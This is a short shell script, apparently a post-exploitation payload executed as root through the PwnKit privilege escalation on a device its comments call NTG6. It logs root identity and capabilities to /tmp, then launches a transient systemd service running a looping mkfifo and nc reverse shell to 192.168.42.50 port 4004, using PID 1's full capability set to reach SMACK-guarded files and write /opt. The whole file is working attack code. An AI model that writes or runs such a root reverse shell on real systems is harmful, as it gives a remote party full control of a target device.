#!/bin/sh
# systemd-root-channel.sh — executed by PwnKit as /tmp/.pkroot (uid 0, CAP_SYS_ADMIN).
# Starts a transient systemd service whose shell dials the phone on :4004. A transient unit is
# spawned by PID 1 with PID 1's full capability bounding set (CapEff 0000003fffffffff on NTG6),
# which is what lets it read SMACK-guarded files and write /opt. No unit files, no boot
# persistence; stop with: touch /tmp/.fcstop
#
# systemd-run on NTG6 does not support --wait/--pipe, so this uses the plain async form.
rm -f /tmp/.fcstop 2>/dev/null
SR=$(ls /usr/bin/systemd-run /lib/systemd/systemd-run /bin/systemd-run 2>/dev/null | head -1)
{
  echo "=== systemd root-channel ==="
  id
  grep -E 'Cap(Inh|Prm|Eff|Bnd)' /proc/self/status 2>/dev/null
  echo "systemd-run=$SR"
} > /tmp/pk_proof.txt 2>&1
chmod 666 /tmp/pk_proof.txt 2>/dev/null

if [ -n "$SR" ]; then
  "$SR" sh -c 'while [ ! -f /tmp/.fcstop ]; do rm -f /tmp/.fcf; mkfifo /tmp/.fcf; cat /tmp/.fcf | /bin/sh -i 2>&1 | nc 192.168.42.50 4004 > /tmp/.fcf; sleep 5; done' >> /tmp/pk_proof.txt 2>&1
  echo "systemd-run rc=$?" >> /tmp/pk_proof.txt 2>&1
else
  echo "NO_SYSTEMD_RUN" >> /tmp/pk_proof.txt 2>&1
fi
chmod 666 /tmp/pk_proof.txt 2>/dev/null
exit 0
